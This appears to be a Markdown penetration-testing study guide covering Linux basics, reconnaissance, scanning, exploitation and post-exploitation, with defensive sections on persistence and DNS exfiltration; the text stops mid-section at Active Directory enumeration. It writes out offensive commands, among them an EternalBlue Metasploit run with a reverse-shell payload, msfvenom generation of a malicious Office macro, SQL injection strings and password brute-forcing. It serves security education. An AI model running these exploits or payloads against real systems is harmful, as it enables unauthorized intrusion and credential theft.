# 🛡️ The Ultimate Cybersecurity Master Guide

<a id="complete-professional-resource-compilation"></a>

**Complete Professional Resource Compilation**

> [!CAUTION]
> **Authorized use only.** The techniques below are for authorized security
> testing, education, and defensive research. Access or testing outside your
> authorization may violate applicable law, contracts, or policy; legal rules
> depend on jurisdiction and circumstances. Obtain written authorization and
> stay within the documented scope. See [LEGAL.md](LEGAL.md).

**Curated practice and research sources:** [Topic-mapped GitHub security collections](Documentation/awesome-hacking-collections-integration.md) · [CTF/ethical lab pathways](PlayBooks/security-training-lab-pathways.md).

**Foundational computing reference:** [Algorithms & Computational Foundations](Algorithms/README.md) explains Dijkstra/A*, OSPF vs BGP, PageRank, searching, sorting, compression, HTTPS cryptography, anomaly detection and reproducible offline exercises.

**Featured PNWC Field Project:** [Cyberdeck Public Reference](Cyberdeck/README.md) · [Complete Documentation Index](DOCUMENTATION_INDEX.md). The Cyberdeck companion covers a portable, consent-first assessment system but does **not** release the private operator portal.

## 🎯 Purpose

The foundational, book-derived technical reference - key takeaways from 70+ professional security books condensed into a single full-lifecycle guide (foundations through exploitation through defense). Unlike [ENHANCED_MASTER_GUIDE.md](ENHANCED_MASTER_GUIDE.md), this file contains no PNWC-specific operational/internal-KB content - it's the "textbook" layer, not the "field experience" layer.

*Incorporating PNWC Internal Knowledge Base & Guides + 70+ Professional Books*

## ⚙️ Function

11 parts covering the complete pentest lifecycle: Foundations, Recon/Enumeration, Vulnerability Assessment, Exploitation, Post-Exploitation, Advanced Topics (AD, cloud, mobile, IoT, wireless), Defensive Security, Specialized Skills (malware/forensics/RE/social engineering), Automation/Tooling, Professional Practice, and a Tradecraft Reference part that links out to the dedicated [Tradecraft/](Tradecraft/README.md) folder for the deepest offensive-tradecraft material (C2, evasion, LOLBins, AD attacks - kept in their own folder rather than duplicated here). Differs from [SPECIALIZED_TOPICS_GUIDE.md](SPECIALIZED_TOPICS_GUIDE.md), which covers emerging/niche domains (AI security, hardware hacking, SDR, space security) not covered in this core lifecycle guide.

## 🏆 Goal

A reader can execute a complete penetration test - from reconnaissance through reporting - using this file as the map and following its **Canonical reference** links to the maintained topic guides and playbooks, escalating to ENHANCED_MASTER_GUIDE.md or Tradecraft/ when they need PNWC-specific operational context or deep offensive tradecraft.

## 📋 When To Use

As the primary technical reference during an engagement, when studying for OSCP/CEH/GPEN, or as the first stop before consulting the more specialized guides.

<a id="master-table-of-contents"></a>
<a id="table-of-contents"></a>
## 📑 Table Of Contents

- [Current Companion Modules (November 2026)](#-current-companion-modules-november-2026)
- [Part I: Foundations](#-part-i-foundations)
  - [Core Cybersecurity Concepts](#core-cybersecurity-concepts)
  - [Linux Command Line Mastery](#linux-command-line-mastery)
  - [Python For Security Professionals](#python-for-security-professionals)
  - [Bash Scripting For Red Teams](#bash-scripting-for-red-teams)
- [Part II: Reconnaissance & Enumeration](#-part-ii-reconnaissance--enumeration)
  - [Information Gathering Techniques](#information-gathering-techniques)
  - [Network Scanning & Discovery](#network-scanning--discovery)
  - [Service Enumeration](#service-enumeration)
  - [Web Application Reconnaissance](#web-application-reconnaissance)
- [Part III: Vulnerability Assessment](#-part-iii-vulnerability-assessment)
  - [Automated Vulnerability Scanning](#automated-vulnerability-scanning)
  - [Manual Vulnerability Testing](#manual-vulnerability-testing)
    - [SQL Injection Testing](#sql-injection-testing)
  - [Web Application Vulnerabilities](#web-application-vulnerabilities)
- [Part IV: Exploitation](#️-part-iv-exploitation)
  - [Metasploit Framework Mastery](#metasploit-framework-mastery)
  - [Buffer Overflow Exploitation](#buffer-overflow-exploitation)
  - [Password Attacks](#password-attacks)
  - [Client-Side Exploitation](#client-side-exploitation)
- [Part V: Post-Exploitation](#️-part-v-post-exploitation)
  - [Privilege Escalation](#privilege-escalation)
  - [Lateral Movement](#lateral-movement)
  - [Persistence Mechanisms: Detection & Response](#persistence-mechanisms-detection--response)
  - [DNS Data-Exfiltration Detection](#dns-data-exfiltration-detection)
  - [Audit Log Protection & Incident Response](#audit-log-protection--incident-response)
  - [C2 Frameworks & Tradecraft](Tradecraft/c2-frameworks.md)
  - [AV/EDR Evasion - Detection & Defense](Tradecraft/av-edr-evasion.md)
  - [Living Off the Land (LOLBins/LOLBAs)](Tradecraft/lolbins-lolbas.md)
- [Part VI: Advanced Topics](#️-part-vi-advanced-topics)
  - [Active Directory Attacks](#active-directory-attacks)
  - [Cloud Security & Exploitation](#cloud-security--exploitation)
  - [Mobile Device Security](#mobile-device-security)
  - [IoT & Hardware Hacking](#iot--hardware-hacking)
  - [Wireless Network Security](#wireless-network-security)
  - [Active Directory - Attacks & Defense](Tradecraft/active-directory.md)
- [Part VII: Defensive Security](#️-part-vii-defensive-security)
  - [Complete Network Hardening](#complete-network-hardening)
  - [Firewall Configuration](#firewall-configuration)
  - [Intrusion Detection With Snort](#intrusion-detection-with-snort)
  - [Security Monitoring With OSSEC / Wazuh](#security-monitoring-with-ossec--wazuh)
  - [Incident Response](#incident-response)
  - [Network Detection & Packet Analysis](Tradecraft/network-detection.md)
- [Part VIII: Specialized Skills](#️-part-viii-specialized-skills)
  - [Malware Types & Detection](#malware-types--detection)
  - [Digital Forensics](#digital-forensics)
  - [Reverse Engineering](#reverse-engineering)
  - [Social Engineering Defense](#social-engineering-defense)
- [Part IX: Automation & Tooling](#️-part-ix-automation--tooling)
  - [Python Automation Scripts](#python-automation-scripts)
  - [Custom Tool Development](#custom-tool-development)
  - [CI/CD For Security](#cicd-for-security)
- [Part X: Professional Practice](#️-part-x-professional-practice)
  - [Penetration Testing Methodology](#penetration-testing-methodology)
  - [Report Writing](#report-writing)
  - [Legal & Ethical Considerations](#legal--ethical-considerations)
- [Part XI: Tradecraft Reference](#-part-xi-tradecraft-reference)
  - [Tradecraft Overview](Tradecraft/README.md)
  - [C2 Frameworks](Tradecraft/c2-frameworks.md)
  - [AV/EDR Evasion - Detection & Defense](Tradecraft/av-edr-evasion.md)
  - [Living Off the Land](Tradecraft/lolbins-lolbas.md)
  - [OSINT & Threat Intelligence](Tradecraft/osint-threat-intel.md)
  - [Network Detection & Packet Analysis](Tradecraft/network-detection.md)
  - [Active Directory - Attacks & Defense](Tradecraft/active-directory.md)
- [Appendices](#-appendices)
- [See Also](#-see-also)

<a id="current-companion-modules-november-2026"></a>
## 💻 Current Companion Modules (November 2026)

The eleven foundational parts above remain the **core learning sequence**. The repository also contains maintained, hands-on modules that extend this overview. Use the links below for current procedures, compatibility caveats, evidence handling, and platform-specific setup; this master guide is an orientation document, not a substitute for validating commands against the target system.

| Topic | Canonical guides and relevant next steps |
| --- | --- |
| Cryptography and key management | [Applied cryptography](Cryptography/applied-crypto.md), [encrypted storage fundamentals](Cryptography/encrypted-storage.md), and [classical ciphers and cryptanalysis](Cryptography/Classical/README.md). Distinguish encryption at rest from authentication. |
| Phishing-resistant account access | [FIDO2, WebAuthn, passkeys, and security-key certification](Cryptography/security-keys-passkeys.md) and [SoloKeys setup](Cryptography/solokeys-guide.md). Certification levels are not FIDO protocol versions; plan spare-key enrollment and account recovery. |
| Experimental removable storage | [PhantomDrive research guide](Cryptography/phantomdrive-guide.md). Treat hidden-storage and deniability claims as a research topic, not a substitute for vetted encryption or verified backups. |
| Operating-system privacy | [OPSEC index](OPSEC/README.md), [Tails USB](OPSEC/tails-usb-setup-guide.md), and [Whonix/Kicksecure setup](OPSEC/whonix-kicksecure-usb-guide.md). Select the operating model based on actual risk, persistence, and network needs. |
| Safe device and data handling | [Press freedom and source protection](OPSEC/press-freedom/README.md), [retention and removal planning](OPSEC/press-freedom/data-retention-removal.md), and [duress/seizure response](OPSEC/press-freedom/duress-seizure-response.md). Respect legal holds and preserve required evidence; no technique guarantees recovery prevention. |
| Portable Cyberdeck assessment system | [Cyberdeck project index](Cyberdeck/README.md), [field network design](Cyberdeck/docs/ARCHITECTURE.md), [authorized workflow](Cyberdeck/docs/ASSESSMENT_WORKFLOW.md), and [evidence handling](Cyberdeck/docs/EVIDENCE_AND_PRIVACY.md). Public documentation only; no proprietary application released. |
| Authorized reconnaissance | [OSINT methodology](OSINT/README.md), [investigation playbook](OSINT/Playbook/README.md), and [network audit playbook](PlayBooks/NetworkAuditPlayBook.md). Confirm written scope and collection limits first. |
| Wireless survey and visibility | [Wardriving guide](Wardriving/README.md), [field workflow](Wardriving/field-workflow.md), [Wireshark master filter catalog](Documentation/wireshark-master-filters.md), and [wireless deauthentication detection](Documentation/wifi-deauthentication-detection.md). Passive surveying is not authorization for interference. |
| Detection and monitoring | [IDS/IPS catalog](IncidentResponse/IDS%26IPS/readme.md), [Kismet–Wazuh wireless lab](IncidentResponse/IDS%26IPS/kismet-wazuh-wireless-lab.md), [nzyme–Wazuh integration](IncidentResponse/IDS%26IPS/nzyme-wazuh-integration.md), and [SIEM reference](IncidentResponse/SIEM/README.md). |
| Deception and incident response | [Honeypot deployment index](IncidentResponse/HoneyPot/readme.md), [Wazuh honeypot integration](IncidentResponse/HoneyPot/wazuh-honeypot-integration.md), and [digital forensics index](IncidentResponse/Digital-Forensics/README.md). Use segmented, monitored lab resources. |
| Software, infrastructure, and cloud | [Web application testing](WebAppSecurity/README.md), [cloud security](Cloud/README.md), [container and Kubernetes security](ContainerSecurity/README.md), and [compliance frameworks](Compliance/README.md). |
| Evidence, logging, and reporting | [Data engineering and telemetry](Data-Engineering/README.md), [network assessment playbook](PlayBooks/NetworkAuditPlayBook.md), [security checklists](Checklists/README.md), and [practical cheat sheets](Documentation/README.md). |
| Specialized devices and analysis | [Specialized topics guide](SPECIALIZED_TOPICS_GUIDE.md), [NanoVNA RF measurement](SDR/nanovna/README.md), [Tsurugi OSINT](OSINT/TSURUGI_LINUX_OSINT_GUIDE.md), and [REMnux malware analysis](ReverseEngineering/remnux-malware-analysis-guide.md). |

**Maintenance note (November 2, 2026):** This companion-module index was reconciled with the repository's current guide paths. Earlier command examples elsewhere in this long-form master document should still be checked against the relevant maintained topic page and current upstream documentation before use.

<a id="part-i-foundations"></a>
## 📖 Part I: Foundations

### Core Cybersecurity Concepts

#### CIA Triad
**Confidentiality** - Data accessible only to authorized parties  
**Integrity** - Data remains unaltered and trustworthy  
**Availability** - Systems and data accessible when needed

#### Defense In Depth
Multiple layers of security controls:
1. Physical security
2. Network security
3. Host security
4. Application security
5. Data security

#### Attack Lifecycle (Cyber Kill Chain)
1. **Reconnaissance** - Information gathering
2. **Weaponization** - Creating exploit payload
3. **Delivery** - Transmitting weapon to target
4. **Exploitation** - Executing code on victim system
5. **Installation** - Installing malware/backdoor
6. **Command & Control** - Remote control channel
7. **Actions on Objectives** - Achieving attacker's goals

---

### Linux Command Line Mastery

#### Essential Linux Commands For Security

##### File System Navigation
```bash
# Navigation
pwd                    # Print working directory
ls -la                 # List all files with details
cd /path/to/dir       # Change directory
find / -name file.txt # Find files
locate filename       # Fast file location
which command         # Find command location
whereis command       # Find command, source, man pages

# File Operations
cat file.txt          # Display file contents
less file.txt         # Page through file
head -n 20 file.txt   # First 20 lines
tail -n 20 file.txt   # Last 20 lines
tail -f /var/log/auth.log  # Follow log file in real-time
grep "pattern" file   # Search for pattern
awk '{print $1}' file # Process columns
sed 's/old/new/g' file  # Stream editor
cut -d: -f1 /etc/passwd  # Extract fields

# File Permissions
chmod 755 file        # Change permissions (rwxr-xr-x)
chmod +x script.sh    # Make executable
chown user:group file # Change ownership
umask 022             # Set default permissions

# Archiving & Compression
tar -czf archive.tar.gz directory/  # Create compressed archive
tar -xzf archive.tar.gz             # Extract archive
zip -r archive.zip directory/       # Create zip
unzip archive.zip                   # Extract zip
gzip file.txt                       # Compress file
gunzip file.txt.gz                  # Decompress file
```

##### Process Management
```bash
# Process Viewing
ps aux                # All running processes
ps aux | grep nginx   # Find specific process
top                   # Interactive process viewer
htop                  # Better process viewer
pstree                # Process tree

# Process Control
kill PID              # Terminate process
kill -9 PID           # Force kill
killall process_name  # Kill by name
pkill -f pattern      # Kill by pattern

# Background/Foreground
command &             # Run in background
jobs                  # List background jobs
fg %1                 # Bring job 1 to foreground
bg %1                 # Send job 1 to background
nohup command &       # Run immune to hangups
```

##### Network Commands
```bash
# Network Information
ip addr show          # Show IP addresses
ip route show         # Show routing table
ifconfig              # Network interfaces (legacy)
netstat -tulpn        # Listening ports
ss -tulpn             # Socket statistics (modern)
lsof -i :80           # What's using port 80

# Network Testing
ping -c 4 host        # Ping 4 times
traceroute host       # Trace route to host
mtr host              # Combined ping/traceroute
nc -zv host 1-1000    # Port scan with netcat
curl -I https://site.com  # HTTP headers
wget https://site.com/file  # Download file

# Network Capture
tcpdump -i eth0       # Capture on interface
tcpdump -i eth0 -w capture.pcap  # Save to file
tcpdump -r capture.pcap  # Read from file
tcpdump port 80       # Capture port 80
tcpdump host 192.168.1.100  # Capture specific host
```

##### User & Permission Management
```bash
# User Information
whoami                # Current user
id                    # User ID and groups
w                     # Logged in users
last                  # Login history
lastlog               # Last login per user

# User Management
useradd username      # Create user
userdel username      # Delete user
passwd username       # Change password
usermod -aG group user  # Add user to group
su - username         # Switch user
sudo command          # Execute as root

# Permission Discovery
sudo -l               # Check sudo privileges
find / -perm -4000 2>/dev/null  # Find SUID binaries
find / -writable -type d 2>/dev/null  # Writable directories
getcap -r / 2>/dev/null  # Find capabilities
```

#### Advanced Linux For Security

##### Process & System Analysis
```bash
# System Information
uname -a              # Kernel info
cat /etc/*-release    # OS version
lsb_release -a        # Distribution info
hostname              # System name
uptime                # System uptime
dmesg                 # Kernel messages

# Hardware Information
lscpu                 # CPU information
lspci                 # PCI devices
lsusb                 # USB devices
lsblk                 # Block devices
df -h                 # Disk space
free -h               # Memory usage

# Service Management (systemd)
systemctl status service  # Check service status
systemctl start service   # Start service
systemctl stop service    # Stop service
systemctl enable service  # Enable at boot
systemctl list-units --type=service  # List services
journalctl -u service     # Service logs
```

##### Log Analysis
```bash
# Common Log Locations
/var/log/auth.log         # Authentication logs
/var/log/syslog           # System logs
/var/log/apache2/         # Apache logs
/var/log/nginx/           # Nginx logs
/var/log/mysql/           # MySQL logs

# Log Analysis Commands
# Failed SSH logins
grep "Failed password" /var/log/auth.log

# Successful SSH logins
grep "Accepted" /var/log/auth.log

# Top attacking IPs
grep "Failed password" /var/log/auth.log | \
  awk '{print $(NF-3)}' | sort | uniq -c | sort -nr | head -10

# Find suspicious sudo usage
grep "sudo" /var/log/auth.log | grep -v "session opened"

# Monitor log in real-time
tail -f /var/log/syslog | grep --line-buffered "ERROR"
```

[Return to Table of Contents](#master-table-of-contents)

---

### Python For Security Professionals

> [!NOTE]
> **Safety reference:** for authorized validation boundaries and response practices, see
> [Safe Validation Workflow](advanced_techniques_supplement.md#safe-validation-workflow).

> [!TIP]
> This section is the repository's beginner Python path. For advanced security Python (Windows `ctypes`,
> debuggers, fuzzing, IDAPython, PyEMU, and short socket/HTTP/subprocess patterns), continue with the
> [Python Pen Testing Cheat Sheet](Documentation/python.md#python-pen-testing-cheat-sheet).

#### Python Basics For Security

##### Essential Python Constructs
```python
#!/usr/bin/env python3

# Variables and Data Types
ip_address = "192.168.1.1"
port = 80
is_vulnerable = True
services = ["ssh", "http", "mysql"]
host_info = {"ip": "192.168.1.1", "os": "Linux"}

# String Operations
banner = "HTTP/1.1 200 OK"
if "HTTP" in banner:
    print("Web server detected")

# String formatting
print(f"Scanning {ip_address}:{port}")
print("Host: {} Port: {}".format(ip_address, port))

# Lists and Iteration
for service in services:
    print(f"Checking {service}")

# Dictionaries
for key, value in host_info.items():
    print(f"{key}: {value}")

# List Comprehension
open_ports = [p for p in range(1, 1001) if check_port(p)]
```

##### File Operations
```python
# Reading files
with open('passwords.txt', 'r') as f:
    passwords = f.readlines()

# Writing files
with open('results.txt', 'w') as f:
    f.write("Scan results:\n")
    for result in results:
        f.write(f"{result}\n")

# Appending to files
with open('log.txt', 'a') as f:
    f.write(f"[{timestamp}] Event logged\n")

# Binary file operations
with open('payload.bin', 'rb') as f:
    data = f.read()

# JSON files
import json
with open('config.json', 'r') as f:
    config = json.load(f)

with open('output.json', 'w') as f:
    json.dump(data, f, indent=4)
```

#### Network Programming

##### Socket Programming
```python
import socket

# TCP Client
def tcp_client(host, port):
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.connect((host, port))
    
    # Send data
    client.send(b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n")
    
    # Receive response
    response = client.recv(4096)
    print(response.decode())
    
    client.close()

# TCP Server
def tcp_server(port):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind(('0.0.0.0', port))
    server.listen(5)
    print(f"[*] Listening on port {port}")
    
    while True:
        client, addr = server.accept()
        print(f"[*] Connection from {addr[0]}:{addr[1]}")
        
        data = client.recv(1024)
        print(f"[*] Received: {data.decode()}")
        
        client.send(b"Message received")
        client.close()

# Port Scanner
def port_scanner(target, ports):
    print(f"Scanning {target}")
    open_ports = []
    
    for port in ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((target, port))
        
        if result == 0:
            print(f"[+] Port {port} is open")
            open_ports.append(port)
        
        sock.close()
    
    return open_ports
```

[Return to Table of Contents](#master-table-of-contents)

---

### Bash Scripting For Red Teams

> [!NOTE]
> **Safety reference:** for authorized validation boundaries and response practices, see
> [Safe Validation Workflow](advanced_techniques_supplement.md#safe-validation-workflow).

Bash automates the repetitive parts of an engagement: variables and command substitution (for example a date stamp with `date +%Y-%m-%d`, or the first address from the Linux-only `hostname -I`), positional arguments with a usage message, prompts with `read -rp` (`read -sp` for silent input), `[[ ]]` tests on files, strings, and integers, a root check with `EUID` rather than `$USER`, `for` and `while` loops, and reading a wordlist line by line with `while IFS= read -r line`. Quote every expansion. Run loops that send traffic, such as a ping sweep, only against an authorized range: "no reply" does not mean a host is down, and `ping -W` units differ between Linux and macOS/BSD.

The cheat sheet has tested, quoted versions of each pattern, including [positional arguments](Scripts/Bash/bash_scripting_cheat-sheet.md#positional-arguments-and-usage-message), the [privilege check](Scripts/Bash/bash_scripting_cheat-sheet.md#privilege-check), [line-by-line file reading](Scripts/Bash/bash_scripting_cheat-sheet.md#read-a-file-line-by-line), and an [authorized /24 ping sweep](Scripts/Bash/bash_scripting_cheat-sheet.md#icmp-ping-sweep-authorized-24-only).

**Canonical reference:** [Bash Scripting Cheat Sheet](Scripts/Bash/bash_scripting_cheat-sheet.md#bash-scripting-cheat-sheet) — this section is a summary.

[Return to Table of Contents](#master-table-of-contents)

<a id="part-ii-reconnaissance--enumeration"></a>
## 🔍 Part II: Reconnaissance & Enumeration

### Information Gathering Techniques

#### Passive Reconnaissance

##### OSINT (Open Source Intelligence)
```bash
# Domain enumeration
whois domain.com
nslookup domain.com
dig domain.com A           # Query record types one at a time;
dig domain.com TXT         # ANY returns minimal answers (RFC 8482)
host -t mx domain.com  # Mail servers
host -t ns domain.com  # Name servers
host -t txt domain.com # TXT records

# Subdomain enumeration
fierce --domain domain.com
sublist3r -d domain.com

# DNS zone transfer
dig axfr @ns1.domain.com domain.com

# Search engines
site:domain.com filetype:pdf
site:domain.com intitle:"index of"
site:domain.com inurl:admin
```

[Return to Table of Contents](#master-table-of-contents)

---

### Network Scanning & Discovery

#### Host Discovery With Nmap
```bash
# Ping sweep
nmap -sn 192.168.1.0/24

# ARP scan (local network)
nmap -PR 192.168.1.0/24

# Disable ping
nmap -Pn 192.168.1.100

# TCP SYN ping
nmap -PS22,80,443 192.168.1.0/24
```

#### Port Scanning
```bash
# Quick scan (top 100 ports)
nmap --top-ports 100 192.168.1.100

# Scan all 65535 ports
nmap -p- 192.168.1.100

# Scan specific ports
nmap -p 22,80,443,3306 192.168.1.100

# TCP SYN scan (stealth)
nmap -sS 192.168.1.100

# Version detection
nmap -sV 192.168.1.100

# OS detection
nmap -O 192.168.1.100

# Aggressive scan
nmap -A 192.168.1.100
```

[Return to Table of Contents](#master-table-of-contents)

---

### Service Enumeration

#### SMB Enumeration (Port 445/139)
```bash
# Nmap SMB scripts
nmap --script smb-enum-shares,smb-enum-users 192.168.1.100
nmap --script smb-os-discovery 192.168.1.100

# enum4linux
enum4linux -a 192.168.1.100

# smbclient
smbclient -L //192.168.1.100 -N
smbclient //192.168.1.100/share -U username
```

[Return to Table of Contents](#master-table-of-contents)

---

### Web Application Reconnaissance

> [!NOTE]
> **Canonical reference:** the dedicated web section is
> [WebAppSecurity/](WebAppSecurity/README.md) - OWASP Top 10 deep-dive and a full
> testing methodology. This section is a summary.

#### Directory & File Enumeration
```bash
# Gobuster
gobuster dir -u http://example.test -w /usr/share/wordlists/dirb/common.txt
gobuster dir -u http://example.test -w wordlist.txt -x php,html,txt

# Dirb
dirb http://example.test
dirb http://example.test wordlist.txt -X .php,.html

# ffuf
ffuf -u http://example.test/FUZZ -w wordlist.txt
ffuf -u http://example.test/FUZZ -w wordlist.txt -mc 200,301,302
```

[Return to Table of Contents](#master-table-of-contents)

<a id="part-iii-vulnerability-assessment"></a>
## 🎯 Part III: Vulnerability Assessment

### Automated Vulnerability Scanning

#### Nikto Web Scanner
```bash
# Basic scan
nikto -h http://example.test

# Scan with specific tests
nikto -h http://example.test -Tuning 1234

# Save output
nikto -h http://example.test -o results.html -Format htm

# Use proxy
nikto -h http://example.test -useproxy http://127.0.0.1:8080
```

[Return to Table of Contents](#master-table-of-contents)

---

### Manual Vulnerability Testing

#### SQL Injection Testing
```bash
# Basic test payloads
' OR '1'='1
' OR '1'='1'--
admin'--

# sqlmap automated testing
sqlmap -u "http://example.test/page?id=1"
sqlmap -u "http://example.test/page?id=1" --dbs
sqlmap -u "http://example.test/page?id=1" -D database --tables
```
---
> 📁 **Deep Dive:** [OSINT & Threat Intelligence](Tradecraft/osint-threat-intel.md)
> covers full OSINT methodology, Shodan/Censys/amass/Maltego/SpiderFoot,
> breach data sources, MISP/OpenCTI threat intel platforms, IOC operationalization,
> and Windows + Linux tool installs for every major OSINT tool.

[Return to Table of Contents](#master-table-of-contents)

---

### Web Application Vulnerabilities

#### Common Web Vulnerabilities
- SQL Injection
- Cross-Site Scripting (XSS)
- Cross-Site Request Forgery (CSRF)
- Remote Code Execution (RCE)
- Local File Inclusion (LFI)
- Remote File Inclusion (RFI)
- Server-Side Request Forgery (SSRF) - folded into [A01:2025](WebAppSecurity/owasp-top-10.md#a01-broken-access-control)
- XML External Entity (XXE) - see [File upload & parser boundaries](WebAppSecurity/file-upload-and-parser-boundaries.md)
- Insecure Deserialization
- Security Misconfiguration

**Canonical reference:** [Web Application Security](WebAppSecurity/README.md) — this section is a summary.

[Return to Table of Contents](#master-table-of-contents)

<a id="part-iv-exploitation"></a>
## ⚔️ Part IV: Exploitation

### Metasploit Framework Mastery

> [!NOTE]
> **Canonical reference:** the [Metasploit Framework guide](Tradecraft/metasploit-framework-guide.md) is the repository's
> canonical Metasploit reference (module architecture, installation and version check, safe console orientation,
> [lab assessment sequence](Tradecraft/metasploit-framework-guide.md#lab-assessment-sequence), evidence and false positives,
> detection and mitigation). Make major Metasploit updates there; this section keeps a short beginner lab walkthrough.
> For defender monitoring and cleanup, see
> [Metasploit and Remote Administration Tools](advanced_techniques_supplement.md#metasploit-and-remote-administration-tools).

#### Basic Metasploit Usage
```bash
# Start Metasploit
msfconsole

# Search for exploits
search type:exploit platform:windows smb

# Use an exploit
use exploit/windows/smb/ms17_010_eternalblue

# Show options
show options

# Set options
set RHOSTS 192.168.1.100
set LHOST 192.168.1.10
set PAYLOAD windows/x64/meterpreter/reverse_tcp

# Run exploit
exploit
```

#### Advanced Session Management
```bash
# Route through compromised host (the legacy `run autoroute` Meterpreter script is deprecated;
# use the post module instead)
run post/multi/manage/autoroute CMD=add SUBNET=10.10.10.0 NETMASK=255.255.255.0

# Port forwarding
portfwd add -l 3389 -p 3389 -r 10.10.10.50

# SOCKS proxy
use auxiliary/server/socks_proxy
set SRVPORT 1080
run -j
```

[Return to Table of Contents](#master-table-of-contents)

---

### Buffer Overflow Exploitation

> [!NOTE]
> **Scope:** this repository does not include an in-depth exploit-development guide; this outline is a
> foundational summary of the classic workflow. Defensive memory-safety and secure-build guidance
> (bounded APIs, compiler hardening, sanitizers and fuzzing, release mitigation checklist) is in
> [Memory Safety and Secure Builds](advanced_techniques_part2.md#memory-safety-and-secure-builds).

#### Stack Buffer Overflow Basics
1. Fuzzing to find crash
2. Controlling EIP
3. Finding bad characters
4. Finding jump point (JMP ESP)
5. Generating shellcode
6. Exploiting the vulnerability

These steps describe the classic 32-bit x86 stack overflow against a lab binary built without modern mitigations (EIP is the 32-bit instruction pointer; x86-64 uses RIP). Stack canaries, non-executable memory (DEP/NX), and ASLR/PIE block or change several of these steps.

[Return to Table of Contents](#master-table-of-contents)

---

### Password Attacks

#### Password Cracking Tools
```bash
# John the Ripper
john --wordlist=rockyou.txt hashes.txt

# Hashcat
hashcat -m 0 -a 0 hashes.txt rockyou.txt

# Hydra (online attacks)
hydra -l admin -P passwords.txt ssh://192.168.1.100
```

[Return to Table of Contents](#master-table-of-contents)

---

### Client-Side Exploitation

#### Malicious Document Generation
```bash
# Generate malicious Office document
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f vba

# Browser exploitation with BeEF
beef-xss
```

[Return to Table of Contents](#master-table-of-contents)

<a id="part-v-post-exploitation"></a>
## ⚔️ Part V: Post-Exploitation

### Privilege Escalation

#### Linux Privilege Escalation
```bash
# Check sudo permissions
sudo -l

# Find SUID binaries
find / -perm -4000 2>/dev/null

# Check cron jobs
cat /etc/crontab
ls -la /etc/cron.*

# LinPEAS automated enumeration
./linpeas.sh
```

#### Windows Privilege Escalation
```bash
# Check privileges
whoami /priv

# PowerUp enumeration
powershell -ep bypass -c ". .\PowerUp.ps1; Invoke-AllChecks"

# WinPEAS automated enumeration
winpeas.exe
```

[Return to Table of Contents](#master-table-of-contents)

---

### Lateral Movement

#### Techniques
- Pass-the-Hash
- Pass-the-Ticket
- Overpass-the-Hash
- Token Impersonation
- Remote Desktop Protocol (RDP)
- Windows Remote Management (WinRM)
- PsExec
- WMI
*See the full deep-dive reference below; each technique includes tools, commands, and Sysmon/KQL detection rules for both Windows and Linux.*
> 📁 **Deep Dive:** [Active Directory Lateral Movement](Tradecraft/active-directory.md#lateral-movement)
> Covers WMI, PsExec, DCOM, pass-the-hash, pass-the-ticket, and Overpass-the-Hash
> with Sysmon/KQL detection for each technique.

[Return to Table of Contents](#master-table-of-contents)

---

<a id="persistence-mechanisms-detection-and-response"></a>
### Persistence Mechanisms: Detection & Response

Persistence is a technique defenders should be able to identify and remove. The table below describes common evidence sources; it does not create or install persistence.

| Platform | Review evidence | Defensive response |
|---|---|---|
| Linux scheduled tasks | `crontab -l`, `/etc/crontab`, `/etc/cron.*`, audit/package records | Compare with approved baselines; preserve suspicious files and timestamps before containment; remove only through incident procedure |
| Linux services | `systemctl list-unit-files`, unit-file ownership and modification times | Validate package and change records; inspect service configuration and referenced binaries; disable/remove only after evidence capture |
| SSH access | `authorized_keys` ownership, change history, and authentication logs | Confirm each key with its owner; revoke unknown keys and rotate affected credentials |
| Windows logon entries | Autoruns inventory, registry change auditing, endpoint telemetry | Verify signer, path, change ticket and owner; isolate and investigate unexpected entries |
| Scheduled tasks | Task Scheduler operational logs, task XML, creator identity and process telemetry | Compare task actions and principals with approved baselines; preserve task metadata before remediation |
| WMI subscriptions | WMI-Activity logs, namespace inventory, endpoint telemetry | Inspect filter/consumer bindings and provenance; remove unauthorized objects after evidence collection |

```mermaid
flowchart LR
    A[Inventory startup locations] --> B[Compare with approved baseline]
    B --> C{Unexpected entry?}
    C -- No --> D[Record review and retain evidence]
    C -- Yes --> E[Preserve metadata and related logs]
    E --> F[Contain affected host under IR plan]
    F --> G[Remove persistence and verify clean state]
```

Do not use commands that create a backdoor, scheduled task, registry autorun, service, or WMI consumer as a demonstration. For a lab, use a prebuilt disposable image with instructor-controlled artifacts and observe the resulting telemetry.

[Return to Table of Contents](#master-table-of-contents)

---

### DNS Data-Exfiltration Detection

DNS logs can help identify covert data transfer, but a single long or unusual query is not proof of exfiltration. Investigate patterns across source host, resolver, domain, time, and endpoint telemetry.

**Review signals:** unusually long or high-entropy labels, repeated queries to a rare domain, many unique subdomains from one host, encoded-looking label sequences, and unexplained volume or regular timing. Check whether the domain belongs to approved software, security products, or a known CDN before escalating.

```mermaid
flowchart LR
    A[Endpoint] -->|DNS request| B[Managed resolver]
    B --> C[DNS query logs]
    C --> D[Normalize host domain time and response]
    D --> E[Baseline against approved services]
    E --> F{Repeated unusual labels or volume?}
    F -- No --> G[Close with documented rationale]
    F -- Yes --> H[Correlate endpoint process and network events]
    H --> I[Preserve evidence and follow incident response]
```

In an isolated training exercise, use synthetic DNS log rows rather than sending encoded file content to a resolver. Record the query, process, user, destination domain, response and time window; do not use public DNS infrastructure to test data-transfer behavior.

[Return to Table of Contents](#master-table-of-contents)

---

<a id="audit-log-protection-and-incident-response"></a>
### Audit Log Protection & Incident Response

Operational systems should preserve audit evidence. Restrict log-administration rights, forward important events to a separately administered collector, monitor changes to logging configuration, and retain records according to policy.

For an authorized disposable lab reset, restore a clean VM snapshot or rebuild the machine after preserving any evidence needed for the exercise. Do not erase or truncate host or domain-controller logs as a cleanup step. If logs are unexpectedly missing or altered, record the time and system state and investigate the change.

[Return to Table of Contents](#master-table-of-contents)

<a id="part-vi-advanced-topics"></a>
## 🗂️ Part VI: Advanced Topics

### Active Directory Attacks

#### Active Directory Enumeration
```bash
# BloodHound collector (bloodhound-python = legacy BloodHound format; for BloodHound CE,
# which is what Kali's `bloodhound` package now installs, use bloodhound-ce-python with the same flags)
bloodhound-python -u username -p password -d domain.local -ns 192.168.1.10 -c all

# PowerView
